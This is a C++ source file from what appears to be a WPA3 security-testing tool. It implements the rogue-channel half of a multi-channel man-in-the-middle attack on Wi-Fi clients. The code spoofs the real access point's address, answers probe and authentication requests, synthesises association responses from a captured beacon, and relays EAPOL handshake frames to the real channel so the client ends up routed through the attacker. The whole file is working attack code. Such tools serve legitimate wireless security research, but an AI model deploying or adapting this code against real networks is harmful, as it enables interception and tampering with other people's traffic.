#include "attacks/mc_mitm/mc_mitm.h"
#include "attacks/mc_mitm/wifi_util.h"
#include "logger/error_log.h"
#include "logger/log.h"
#include "net_parser/channel_defs.h"
#include "net_parser/dot11/dot11_defs.h"
#include "net_parser/dot11/ie.h"
#include "net_parser/dot11/mgmt.h"
#include "net_parser/radiotap_defs.h"
#include "system/hw_capabilities.h"

namespace wpa3_tester {
using namespace std;
using namespace chrono;

void McMitm::send_to_rogue(const frame_raw_t &raw) const { sock_rogue->send(raw, netconfig.rogue_channel); }

FrameProcess McMitm::handle_probe(const MacAddr addr2, const frame_raw_t &raw) {
	const uint16_t rt_len = radiotap::get_rt_len(raw);
	if(raw.size() < rt_len + sizeof(dot11::MgmtHdr)) { return CONTINUE; }
	const auto *h = reinterpret_cast<const dot11::MgmtHdr *>(raw.data() + rt_len);
	if(h->type() != dot11::TYPE_MGMT) { return CONTINUE; }
	if(h->subtype() == dot11::MGMT_PROBE_RESP) { return STOP; }
	if(h->subtype() != dot11::MGMT_PROBE_REQ) { return CONTINUE; }
	const bool directed = h->addr1 == MacAddr(ap.get(SK::mac));
	const bool wildcard = h->addr1 == MacAddr::broadcast();
	if(!directed && !wildcard) { return STOP; }
	if(addr2 == client_state.get_mac() && client_state.get_state() == ClientState::Sent_to_rogue) {
		client_state.update_state(ClientState::Finding);
	}
	frame_raw_t resp = probe_resp;
	const uint16_t prt_len = radiotap::get_rt_len(resp);
	if(resp.size() >= prt_len + offsetof(dot11::MgmtHdr, addr1) + 6) {
		ranges::copy(addr2.bytes, resp.begin() + static_cast<ptrdiff_t>(prt_len + offsetof(dot11::MgmtHdr, addr1)));
	}
	send_to_rogue(resp);
	display_traffic(raw, "Rogue channel", " -- Replied");
	return STOP;
}

FrameProcess McMitm::handle_open_auth(const MacAddr &addr2, const frame_raw_t &raw) {
	const uint16_t rt_len = radiotap::get_rt_len(raw);
	if(raw.size() < rt_len + sizeof(dot11::MgmtHdr) + sizeof(dot11::AuthFixed)) { return CONTINUE; }
	const auto *h = reinterpret_cast<const dot11::MgmtHdr *>(raw.data() + rt_len);
	if(h->type() != dot11::TYPE_MGMT || h->subtype() != dot11::MGMT_AUTH) { return CONTINUE; }
	const uint8_t *p = raw.data() + rt_len + sizeof(dot11::MgmtHdr);
	const auto alg = static_cast<dot11::AuthAlg>(p[0] | (uint16_t{ p[1] } << 8));
	const auto seq = static_cast<dot11::AuthSeq>(p[2] | (uint16_t{ p[3] } << 8));
	if(alg == dot11::AUTH_ALG_OPEN && seq == dot11::AUTH_SEQ_REQ) {
		const auto resp = dot11::make_auth(
			addr2, ap.get(SK::mac), ap.get(SK::mac), dot11::AUTH_ALG_OPEN, dot11::AUTH_SEQ_RESP, dot11::STATUS_SUCCESS);
		send_to_rogue(ensure_radiotap(resp));
		display_traffic(raw, "Rogue channel", " -- Replied");
		client_state.update_state(ClientState::Authenticated);
		return STOP;
	}
	return CONTINUE;
}

void McMitm::send_synth_assoc_resp(const MacAddr &sta_mac) const {
	const MacAddr rogue_mac = ap.get(SK::mac);
	const uint16_t rt_len = radiotap::get_rt_len(beacon_raw_);
	const size_t fixed_off = rt_len + sizeof(dot11::MgmtHdr);
	dot11::CapInfo caps = dot11::CAP_ESS;
	if(beacon_raw_.size() >= fixed_off + dot11::BEACON_FIXED) {
		const uint8_t *cp = beacon_raw_.data() + fixed_off + 10; // skip timestamp(8)+interval(2)
		caps = static_cast<dot11::CapInfo>(cp[0] | (uint16_t{ cp[1] } << 8));
	}
	auto frame = dot11::make_assoc_resp(sta_mac, rogue_mac, rogue_mac, caps, dot11::STATUS_SUCCESS, 1);
	const size_t ie_start = fixed_off + dot11::BEACON_FIXED;
	if(beacon_raw_.size() > ie_start) {
		const uint8_t *ies = beacon_raw_.data() + ie_start;
		const size_t ie_len = beacon_raw_.size() - ie_start;
		dot11::foreach_ie(ies, ie_len, [&](const uint8_t tag_u8, const std::span<const uint8_t> data) {
			const auto tag = static_cast<dot11::IE>(tag_u8);
			if(tag == dot11::IE_SSID || tag == dot11::IE_TIM || tag == dot11::IE_DS_PARAM_SET) { return; }
			if(tag == dot11::IE_HT_OPERATION && data.size() >= 1) {
				std::vector ht(data.begin(), data.end());
				ht[0] = netconfig.rogue_channel.ch_num;
				dot11::push_ie(frame, tag, std::span<const uint8_t>{ ht });
				return;
			}
			dot11::push_ie(frame, tag, data);
		});
	}
	strip_power_mgmt_caps(frame);
	send_to_rogue(ensure_radiotap(frame));
}

FrameProcess McMitm::handle_assoc_request(const MacAddr &addr2, const frame_raw_t &raw) {
	if(hooks && hooks->on_assoc_request(*this, raw, addr2)) { return STOP; }
	const uint16_t rt_len = radiotap::get_rt_len(raw);
	if(raw.size() < rt_len + sizeof(dot11::MgmtHdr)) { return CONTINUE; }
	const auto *h = reinterpret_cast<const dot11::MgmtHdr *>(raw.data() + rt_len);
	if(h->type() != dot11::TYPE_MGMT) { return CONTINUE; }
	if(h->subtype() != dot11::MGMT_ASSOC_REQ && h->subtype() != dot11::MGMT_REASSOC_REQ) { return CONTINUE; }
	send_synth_assoc_resp(addr2);
	auto relayed = ensure_radiotap(raw);
	strip_power_mgmt_caps(relayed);
	send_to_real(relayed);
	client_state.update_state(ClientState::Associated);
	display_traffic(raw, "Rogue channel", " -- Replied");
	return STOP;
}

FrameProcess McMitm::handle_eapol_rogue(const MacAddr addr1, const MacAddr addr2, const frame_raw_t &raw) {
	// EAPOL STA -> AP
	if(addr1 == MacAddr(ap.get(SK::mac)) && addr2 == client_state.get_mac() && is_eapol(raw)) {
		const auto eapol_msg = get_eapol_msg_num(raw);
		if(eapol_msg == EapolMsg::Msg2 || eapol_msg == EapolMsg::Msg4) {
			log(LogLevel::INFO, "Rogue channel: EAPOL {}/4 from STA -> AP real channel", static_cast<int>(eapol_msg));
			send_to_real(raw);
		}
		if(eapol_msg == EapolMsg::Msg4 && client_state.get_state() >= ClientState::Sent_to_rogue) {
			client_state.update_state(ClientState::GotMitm);
			if(hooks) { hooks->on_client_connected(*this); }
			if(only_to_mitm) { stop_mitm = true; }
		}
		return STOP;
	}
	return CONTINUE;
}

void McMitm::handle_disconnect_rogue(const frame_raw_t &raw) {
	const uint16_t rt_len = radiotap::get_rt_len(raw);
	if(raw.size() < rt_len + sizeof(dot11::MgmtHdr)) { return; }
	const auto *h = reinterpret_cast<const dot11::MgmtHdr *>(raw.data() + rt_len);
	if(h->type() != dot11::TYPE_MGMT) { return; }
	const bool is_deauth = h->subtype() == dot11::MGMT_DEAUTH;
	const bool is_disassoc = h->subtype() == dot11::MGMT_DISASSOC;
	if(!is_deauth && !is_disassoc) { return; }
	if(is_deauth) {
		uint16_t reason = 0;
		if(raw.size() >= rt_len + sizeof(dot11::MgmtHdr) + 2) {
			const uint8_t *p = raw.data() + rt_len + sizeof(dot11::MgmtHdr);
			reason = p[0] | (uint16_t{ p[1] } << 8);
		}
		log(LogLevel::INFO, "Rogue channel: client Deauth reason={}", reason);
	}
	if(client_state.get_state() < ClientState::GotMitm) {
		client_state.update_state(ClientState::Target_disconnected);
	} else if(is_disassoc) {
		client_state.update_state(ClientState::Authenticated);
	} else {
		client_state.update_state(ClientState::Sent_to_rogue);
	}
}

void McMitm::power_mgmt_response_rogue(MacAddr addr2, const frame_raw_t &raw) const {
	const uint16_t rt_len = radiotap::get_rt_len(raw);
	if(!rt_len || raw.size() < rt_len + sizeof(dot11::FrameControl)) { return; }
	const auto &hdr = *reinterpret_cast<const dot11::MgmtHdr *>(raw.data() + rt_len);
	const uint8_t type = hdr.type();
	const uint8_t subtype = hdr.subtype();
	const bool is_ps_poll = type == dot11::TYPE_CTRL && subtype == dot11::CTRL_PS_POLL;
	const size_t min_hdr = is_ps_poll ? offsetof(dot11::MgmtHdr, addr2) + MacAddr::len : sizeof(dot11::MgmtHdr);
	if(raw.size() < rt_len + min_hdr) { return; }
	if(hdr.addr1 != MacAddr(ap.get(SK::mac))) { return; }
	if(client_state.get_mac() != addr2) { return; }
	const bool is_null = type == dot11::TYPE_DATA && (subtype == dot11::DATA_NULL || subtype == dot11::QOS_NULL);
	if(!(is_ps_poll || (is_null && hdr.is_set(dot11::FC1_PWR_MGMT)))) { return; }
	log(LogLevel::WARNING, "Rogue channel: client {} going to sleep - waking with Null Data", addr2);
	send_to_rogue(dot11::make_null_data(addr2, MacAddr(ap.get(SK::mac))));
}

void McMitm::handle_rx_rogue_chan(const frame_raw_t &raw) {
	if(raw.size() < radiotap::RT_HDR_SIZE) { return; }
	const uint16_t rt_len = radiotap::get_rt_len(raw);
	if(raw.size() < rt_len + sizeof(dot11::FrameControl)) { return; }
	const uint16_t freq = radiotap::get_channel_freq(raw, rt_len);
	if(freq && freq != dot11::channel_to_freq(netconfig.rogue_channel)) { return; }
	const auto *h = reinterpret_cast<const dot11::MgmtHdr *>(raw.data() + rt_len);
	auto [addr1, addr2] = get_addrs(raw);
	if(addr2 == MacAddr() && h->type() != dot11::TYPE_CTRL) {
		log(LogLevel::DEBUG, "Rogue_cannel: Unknown frame type");
		return;
	}
	if(h->type() == dot11::TYPE_MGMT && h->subtype() == dot11::MGMT_BEACON) { return; }
	power_mgmt_response_rogue(addr2, raw);
	if(h->type() == dot11::TYPE_CTRL) { return; }
#define SOLVE_OR_CONTINUE(handle_fun)                                                                                  \
	if(handle_fun) return;
	SOLVE_OR_CONTINUE(handle_probe(addr2, raw))
	SOLVE_OR_CONTINUE(handle_open_auth(addr2, raw))
	SOLVE_OR_CONTINUE(handle_assoc_request(addr2, raw))
	SOLVE_OR_CONTINUE(handle_eapol_rogue(addr1, addr2, raw))
#undef SOLVE_OR_CONTINUE
	if(addr2 == MacAddr(ap.get(SK::mac))) { // AP ->
		if(client_state.get_mac() == addr1 || client_state.get_state() > ClientState::Target_disconnected) {
			display_traffic(raw, "Rogue channel");
		}
	} else if(addr1 == MacAddr(ap.get(SK::mac))) { // -> AP
		if(client_state.get_mac() == addr2) {
			handle_disconnect_rogue(raw);
			send_to_real(raw);
			display_traffic(raw, "Rogue channel", " -- MitM'ing");
		}
	} else if(client_state.get_mac() == addr1 || client_state.get_mac() == addr2) {
		display_traffic(raw, "Rogue channel", "_");
	}
}
}
